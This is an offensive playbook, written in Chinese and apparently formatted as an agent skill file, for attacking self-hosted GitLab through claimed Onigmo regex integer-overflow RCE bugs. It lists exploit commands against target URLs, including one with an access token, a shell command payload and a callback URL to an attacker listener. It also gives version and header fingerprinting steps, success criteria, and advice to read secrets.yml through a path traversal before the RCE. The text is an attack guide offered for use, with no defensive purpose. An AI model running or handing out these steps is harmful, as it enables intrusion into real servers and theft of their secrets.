---
name: gitlab-2026-rce-pack
aliases: ["gitlab那台能不能打10.0", "整数溢出拿gitlabshell", "自建gitlab版本对得上洞", "gitlab一把梭的洞有哪些"]
description: "Use when 目标跑 GitLab（Onigmo 整数溢出 RCE 10.0）。"
version: 1.0.0
tags: [gitlab, gitlab-ce, gitlab-ee, onigmo, ruby-regex, integer-overflow, cwe-190, org-mode, org-file, todo-directive, ci-cd, rules-exists, regexp, rce, unauth, preauth, cvss-10, cisa-kev, cve-2026-97229, 97229, gitlab-ghost, ci-lint, glpat, git-user]
---

# GitLab 2026 RCE 包（Onigmo 整数溢出家族）

```
根因同一个：Ruby Onigmo 正则编译器整数溢出（CWE-190）
两个入口：仓库里的 .org 文件 / CI-CD 的 rules:exists:regexp
结果：以 git 账户执行命令
```

## 入口一：Org-mode 渲染（未认证，CVSS 10.0）

**影响：所有 GitLab CE/EE 从 7.0（2014）到 2026-10-21 补丁前。**

链：
```
1. 仓库里放一个 .org 文件，含 #+TODO: 指令 + 500+ 交替状态
2. 任何人浏览该文件 → GitLab 调 Org-mode renderer
3. renderer 为关键词着色构造正则 → Onigmo 整数溢出
4. → 堆破坏 → 代码执行
```

**关键：浏览仓库就会触发，不需要任何账号。**

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/googlesky__CVE-2026-[PWD]
python3 poc.py --help          # check | payload | exploit | selftest
python3 poc.py check   https://TARGET
python3 poc.py exploit https://TARGET/<group>/<repo>/-/blob/main/poc.org
```

## 入口二：CI/CD Regex（CVE-2026-97229，CVSS 10.0，KEV）

```
1. .gitlab-ci.yml 里写 rules:exists:regexp 带恶意正则
2. 仓库路径用 UTF-8 字符
3. 打未认证 CI lint 端点
4. → 以 git 账户执行
```

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/wa6n3r__cve-2026-97229
python cve_2026_97229.py \
  --url https://gitlab.example \
  --project attacker/public-poc \
  --token glpat-xxxx \
  --cmd "id; uname -a" \
  --callback-url 10.0.0.5:8000
```

`--token` 需要一个能推项目的低权 token（注册账号即可）。

## 判据

```
L1  版本 < 补丁线（/help 页或 /api/v4/version）  → 面在
L2  poc.py check 返回 VULNERABLE                → Onigmo 版本命中
L3  --cmd 回连或回显                             → RCE
```

## 指纹

```
/help 页  /users/sign_in  /api/v4/version
响应头 x-gitlab-meta / gitlab-workhorse
```

## 坑

- **仓库浏览型入口不需要任何凭据**，但要求目标仓库里有能被匿名浏览的 .org 文件。
  公开项目直接可用；私有项目需要先有一个低权账号。
- CI 入口需要 `--token`（能推分支的即可），门槛更低但要求 CI 开着。
- Onigmo 溢出在不同 Ruby 版本上堆布局不同，PoC 的 `selftest` 先跑。
- 同产品另一个洞：**CVE-2026-85706 Workhorse 路径穿越任意文件读**（`gitlab-path-traversal-file-read`）。
  两个一起看：先读 `secrets.yml`，再 RCE。

## 关联

`gitlab-path-traversal-file-read`、`gitlab-graphql-unauth`、`gitlab-diffpatch-rce`（Gitea）。
